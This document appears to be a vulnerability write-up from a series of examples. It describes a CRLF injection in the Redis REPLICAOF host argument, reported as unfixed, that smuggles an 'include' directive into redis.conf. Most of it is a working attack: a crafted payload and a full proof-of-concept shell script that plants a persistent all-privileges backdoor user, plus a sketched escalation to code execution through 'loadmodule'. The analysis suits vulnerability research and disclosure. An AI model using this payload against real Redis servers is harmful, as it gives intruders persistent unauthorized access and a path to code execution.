# Example 3 — Redis REPLICAOF CRLF Injection → Persistent Backdoor

**CVSS:** 7.2 High | **CWE:** CWE-93 | **Privilege:** Admin  
**Affected:** All versions since 5.0.0 (confirmed 7.4.9, 8.2.6) | **Fixed:** Not fixed

---

## Which Phase Caught It

**Phase 4 (Variant Hunting):** After confirming the Sentinel CRLF injection, searched `config.c` for all `sdscatsds`/`sdscatprintf("%s")` calls in config rewrite paths not protected by `sdscatrepr`. Line 1477 matched.

---

## Sink → Input Chain

```
SINK:   sdscatprintf(sdsempty(), "%s %s %d", name, server.masterhost, port)
        in rewriteConfigReplicaOfOption()  [config.c:1477]
          ↑
        server.masterhost = sdsnew(ip)     [replication.c:3524]
        ← ip = c->argv[1]->ptr             ← REPLICAOF host argument
          ↑
INPUT:  REPLICAOF <host> <port>
        → No CRLF validation on host argument
```

## Why No Validation?

`replicaofCommand()` validates the port (0–65535) but performs zero validation on the host string:

```c
void replicaofCommand(client *c) {
    long port;
    // Port is validated:
    if (getRangeLongFromObjectOrReply(c, c->argv[2], 0, 65535, &port, ...) != C_OK)
        return;
    
    // Host is NOT validated — stored directly:
    replicationSetMaster(c->argv[1]->ptr, port);
    //                   ^^^^^^^^^^^^^^^
    //                   No strchr(host, '\n'), no control char check
}

// replicationSetMaster:
server.masterhost = sdsnew(ip);  // copies verbatim
```

## Payload Construction

The format string is `"%s %s %d"` → `replicaof <host> <port>`. To get a clean injection:
- Embed a "fake" port in the host to complete the `replicaof` line: `127.0.0.1 6379`
- Add `\r\n` to start a new line
- Add your directive
- Add `\r\n# ` to comment out the real port number

```
Host value: "127.0.0.1 6379\r\ninclude /conf/backdoor.conf\r\n# "
Real port:  9999

sdscatprintf output:
  "replicaof 127.0.0.1 6379\r\ninclude /conf/backdoor.conf\r\n#  9999"

Written to redis.conf as:
  replicaof 127.0.0.1 6379        ← valid, complete
  include /conf/backdoor.conf     ← INJECTED
  #  9999                         ← real port, now a comment
```

## PoC

```bash
# Setup
mkdir -p /tmp/redis-poc
cat > /tmp/redis-poc/redis.conf << 'EOF'
port 16394
save ""
loglevel notice
EOF
cat > /tmp/redis-poc/backdoor.conf << 'EOF'
user backdoor on ~* &* +@all >secret99
EOF
docker run -d --name redis-poc \
  -p 16394:16394 \
  -v /tmp/redis-poc:/conf \
  redis:7.4 redis-server /conf/redis.conf

# Inject (as admin user)
redis-cli -p 16394 \
  REPLICAOF $'127.0.0.1 6379\r\ninclude /conf/backdoor.conf\r\n# ' 9999
redis-cli -p 16394 CONFIG REWRITE

# Verify injection
grep -A3 "replicaof" /tmp/redis-poc/redis.conf
# replicaof 127.0.0.1 6379
# include /conf/backdoor.conf
# #  9999

# Restart and verify backdoor
docker restart redis-poc && sleep 3
redis-cli -p 16394 AUTH backdoor secret99   # → OK
redis-cli -p 16394 ACL LIST | grep backdoor # → user backdoor on ... +@all
```

## Why `include` Beats `requirepass`

In Redis 7+, `CONFIG REWRITE` appends `user default on nopass` AFTER the `requirepass` line, overriding it. The `include` payload sidesteps this by creating a new, separate user that is never touched by the default user's `nopass` flag.

## Impact Maximization Path

1. Initial payload: `requirepass pwned` → BLOCKED by `user default on nopass` (Redis 7+)
2. Pivoted to: `include /conf/backdoor.conf` → **NOT BLOCKED** → backdoor user persists
3. Could escalate to RCE: `include /conf/evil.conf` with `loadmodule /tmp/evil.so` (needs .so file)
